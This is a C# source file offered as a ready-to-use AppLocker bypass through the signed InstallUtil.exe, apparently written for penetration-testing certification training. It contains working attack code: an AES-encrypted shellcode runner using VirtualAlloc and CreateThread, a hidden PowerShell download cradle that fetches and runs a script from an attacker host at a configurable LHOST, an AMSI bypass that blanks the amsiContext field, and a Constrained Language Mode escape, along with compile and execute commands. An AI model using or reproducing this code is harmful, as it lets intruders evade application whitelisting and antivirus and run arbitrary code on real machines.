/*
╔══════════════════════════════════════════════════════════════════════════════╗
║       APPLOCKER BYPASS — InstallUtil (GENERIC Multi-Payload)                 ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  WHY THIS WORKS:                                                             ║
║  AppLocker whitelists Microsoft-signed binaries in C:\Windows\.              ║
║  InstallUtil.exe is Microsoft-signed and runs .NET assemblies (DLLs).        ║
║  When called with /U, it invokes the Uninstall() method of any class        ║
║  decorated with [RunInstaller(true)]. Our payload lives there.              ║
║                                                                              ║
║  THREE PAYLOAD MODES (uncomment the one you need):                           ║
║    Mode A: AES Shellcode Runner (self-contained, no PowerShell)             ║
║    Mode B: Download Cradle (pulls PS1 from HTTP, most flexible)             ║
║    Mode C: CLM Bypass Runspace (when you need FullLanguage PS)              ║
║                                                                              ║
║  COMPILE:                                                                    ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^                 ║
║      /target:library /platform:x64 /unsafe ^                                ║
║      /out:bypass.dll applocker_installutil.cs                                ║
║                                                                              ║
║    For Mode C (CLM), add reference:                                          ║
║      /reference:C:\Windows\assembly\GAC_MSIL\                                ║
║        System.Management.Automation\1.0.0.0__31bf3856ad364e35\               ║
║        System.Management.Automation.dll                                      ║
║                                                                              ║
║  EXECUTE:                                                                    ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe ^          ║
║      /logfile= /LogToConsole=false /U bypass.dll                             ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
*/

using System;
using System.Net;
using System.Collections;
using System.Configuration.Install;
using System.Runtime.InteropServices;
using System.Security.Cryptography;

// ============================================================
// PAYLOAD SELECTION — Uncomment ONE mode
// ============================================================
// #define MODE_A_SHELLCODE    // AES shellcode runner (no PowerShell)
#define MODE_B_CRADLE       // Download cradle (most flexible)
// #define MODE_C_CLM          // CLM bypass runspace

[System.ComponentModel.RunInstaller(true)]
public class Bypass : Installer
{
    // ============================================================
    // CONFIG — CHANGE THESE
    // ============================================================
    static string LHOST = "192.168.45.175";
    static string LPORT = "80";

    // ============================================================
    // Win32 API imports (for Mode A — shellcode execution)
    // ============================================================
    [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
    static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize,
        uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll")]
    static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize,
        IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

    [DllImport("kernel32.dll")]
    static extern UInt32 WaitForSingleObject(IntPtr hHandle, UInt32 dwMilliseconds);

    // ============================================================
    // ENTRY POINT — InstallUtil calls this with /U flag
    // ============================================================
    public override void Uninstall(IDictionary savedState)
    {
#if MODE_A_SHELLCODE
        RunShellcode();
#elif MODE_B_CRADLE
        RunCradle();
#elif MODE_C_CLM
        RunCLMBypass();
#else
        RunCradle();  // Default to cradle
#endif
    }

    // ============================================================
    // MODE A: AES SHELLCODE RUNNER (No PowerShell needed)
    // ============================================================
    // Self-contained: decrypts AES shellcode and executes directly
    // Pro: No PowerShell, no child processes, everything in-process
    // Con: Must recompile when shellcode changes

    static void RunShellcode()
    {
        // AES parameters — REPLACE with output from:
        // python3 aes_encoder.py agent.bin -p "P@ss" -o csharp
        string aesPassword = "OSEPPassword2024!";
        int aesIterations = 100000;

        byte[] salt = new byte[16] {
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };
        byte[] iv = new byte[16] {
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };
        // REPLACE with your encrypted shellcode
        byte[] enc = new byte[] { 0x00, 0x01, 0x02, 0x03 };

        // Derive key
        var kdf = new Rfc2898DeriveBytes(aesPassword, salt, aesIterations,
            HashAlgorithmName.SHA256);
        byte[] key = kdf.GetBytes(32);

        // Decrypt
        var aes = Aes.Create();
        aes.Key = key; aes.IV = iv;
        aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.PKCS7;
        byte[] shellcode = aes.CreateDecryptor()
            .TransformFinalBlock(enc, 0, enc.Length);
        aes.Dispose(); kdf.Dispose();

        // Execute
        IntPtr mem = VirtualAlloc(IntPtr.Zero, (uint)shellcode.Length, 0x3000, 0x40);
        Marshal.Copy(shellcode, 0, mem, shellcode.Length);
        IntPtr hThread = CreateThread(IntPtr.Zero, 0, mem, IntPtr.Zero, 0, IntPtr.Zero);
        WaitForSingleObject(hThread, 0xFFFFFFFF);
    }

    // ============================================================
    // MODE B: DOWNLOAD CRADLE (Most Flexible)
    // ============================================================
    // Downloads and runs ps_runner_cradle.ps1 from your HTTP server
    // Pro: Change payload without recompiling, cradle handles AMSI+AES
    // Con: Spawns PowerShell (but WMI isn't needed here — InstallUtil
    //      itself is the trusted parent process)

    static void RunCradle()
    {
        string url = "http://" + LHOST + ":" + LPORT + "/ps_runner_cradle.ps1";

        // Use System.Management.Automation if available (CLM bypass)
        // Otherwise fall back to Process.Start
        try
        {
            // Try loading PowerShell SDK dynamically
            var psType = Type.GetType(
                "System.Management.Automation.PowerShell, " +
                "System.Management.Automation, Version=3.0.0.0, " +
                "Culture=neutral, PublicKeyToken=31bf3856ad364e35");

            if (psType != null)
            {
                // SDK available — use runspace (bypasses CLM too)
                RunCradleViaRunspace(url);
                return;
            }
        }
        catch { }

        // Fallback: use Process.Start
        var psi = new System.Diagnostics.ProcessStartInfo();
        psi.FileName = "powershell.exe";
        psi.Arguments = "-ep bypass -w hidden -nop -c \"IEX(New-Object Net.WebClient).DownloadString('" + url + "')\"";
        psi.WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden;
        psi.CreateNoWindow = true;
        System.Diagnostics.Process.Start(psi);
    }

    static void RunCradleViaRunspace(string url)
    {
        // This requires System.Management.Automation reference at compile time
        // If not available, the try/catch in RunCradle() catches it
        var rs = System.Management.Automation.Runspaces.RunspaceFactory.CreateRunspace();
        rs.Open();

        // AMSI bypass
        var amsi = System.Management.Automation.PowerShell.Create();
        amsi.Runspace = rs;
        amsi.AddScript("$t=[Ref].Assembly.GetTypes()|%{if($_.Name -like '*iUtils'){$_}};$f=$t.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'};$f.SetValue($null,[IntPtr]::Zero)");
        amsi.Invoke(); amsi.Dispose();

        // Download and execute cradle
        var ps = System.Management.Automation.PowerShell.Create();
        ps.Runspace = rs;
        ps.AddScript("IEX(New-Object Net.WebClient).DownloadString('" + url + "')");
        ps.Invoke(); ps.Dispose();
        rs.Close();
    }

    // ============================================================
    // MODE C: CLM BYPASS RUNSPACE
    // ============================================================
    // Creates FullLanguage runspace, runs inline PowerShell
    // Use when: target has CLM + AppLocker, and you need PS features

    static void RunCLMBypass()
    {
        string url = "http://" + LHOST + ":" + LPORT + "/ps_runner_cradle.ps1";

        var rs = System.Management.Automation.Runspaces.RunspaceFactory.CreateRunspace();
        rs.Open();

        var amsi = System.Management.Automation.PowerShell.Create();
        amsi.Runspace = rs;
        amsi.AddScript("$t=[Ref].Assembly.GetTypes()|%{if($_.Name -like '*iUtils'){$_}};$f=$t.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'};$f.SetValue($null,[IntPtr]::Zero)");
        amsi.Invoke(); amsi.Dispose();

        var ps = System.Management.Automation.PowerShell.Create();
        ps.Runspace = rs;
        ps.AddScript("IEX(New-Object Net.WebClient).DownloadString('" + url + "')");
        ps.Invoke(); ps.Dispose();
        rs.Close();
    }
}
